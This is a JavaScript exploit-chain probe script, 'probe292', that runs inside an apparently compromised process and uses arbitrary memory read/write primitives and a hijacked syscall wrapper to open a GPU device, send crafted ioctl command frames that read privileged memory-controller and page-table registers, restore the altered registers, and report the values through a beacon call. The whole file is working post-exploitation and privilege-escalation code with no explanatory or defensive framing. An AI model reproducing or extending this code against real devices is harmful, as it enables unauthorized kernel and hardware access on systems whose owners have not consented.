// probe292 — read GMC aperture HIGH (0x2986), then test frame-close + a second
// read of the vmid-1 PT base LOW (0x28ed). Config readback via COPY_DATA->0x226e.
// R0: open
// R1: [read orig][frame COPY_DATA 0x2986 -> 0x226e]
// R2: read back (aperture high)
// R3: close 0xc0088133 (reset frame state)
// R4: [frame COPY_DATA 0x28ed -> 0x226e]
// R5: read back (PT base low)
// R6: restore TF regs
globalThis.POC_ROUNDS = 7;
globalThis.POC_QUIET = false;
const READ = 0x40108129, WRITE = 0x80048128, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, ro1 = 0, ro2 = 0, ro3 = 0, F2 = 0, F3 = 0, C = 0, W = 0, fd = -1;
let oA = 0, oS = 0, hA = 0, hS = 0, pA = 0, pS = 0, r = [], e = -9, rf1 = -2;
function mkframe(F, src) {
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); // COPY_DATA 6dw
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);        // src reg
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e); // dst 0x226e
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  ro1 = malloc(16); ro2 = malloc(16); ro3 = malloc(16); W = malloc(16); C = malloc(8);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  F2 = malloc(72); F3 = malloc(72);
  mkframe(F2, 0x00002986);
  mkframe(F3, 0x000028ed);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function u32(a) { const b = native_context.stage.backing; return stage_view.getUint32(a - b, true) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro1], tag: 'read0' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F2], tag: 'frameH' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 2) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro2], tag: 'readH' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F3], tag: 'frameP' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 5) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro3], tag: 'readP' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  write64(W, oA); write32(W + 8, oS); write32(W + 0xc, 0);
  return [{ rax: 54, address: t.syscall_wrapper, args: [fd, WRITE, W], tag: 'restore' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) {
    oA = u64(ro1); oS = u32(ro1 + 8);
    rf1 = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
    try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[3])), 4, 'e'), 0); } catch (x) { e = -3; }
  } else {
    r[R] = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[2])), 4, 'e'), 0); } catch (x) { e = -3; }
    if (R === 2) { hA = u64(ro2); hS = u32(ro2 + 8); }
    if (R === 5) { pA = u64(ro3); pS = u32(ro3 + 8); }
  }
  return R + 1 >= 7;
}
function poc_finish() {
  const h = (v) => '0x' + v.toString(16);
  const apHi = (hA >> 8n) & 0xffffffffn;
  const ptLo = (pA >> 8n) & 0xffffffffn;
  beacon('P292', `fd=${fd}|orig=${h(oA)}/${h(BigInt(oS))}` +
    `|frameH=${rf1}|apHi=${h(apHi)}/${h(hS)}` +
    `|close=${r[3]}|frameP=${r[4]}|ptLo=${h(ptLo)}/${h(pS)}|restore=${r[6]}|e${e}`);
}
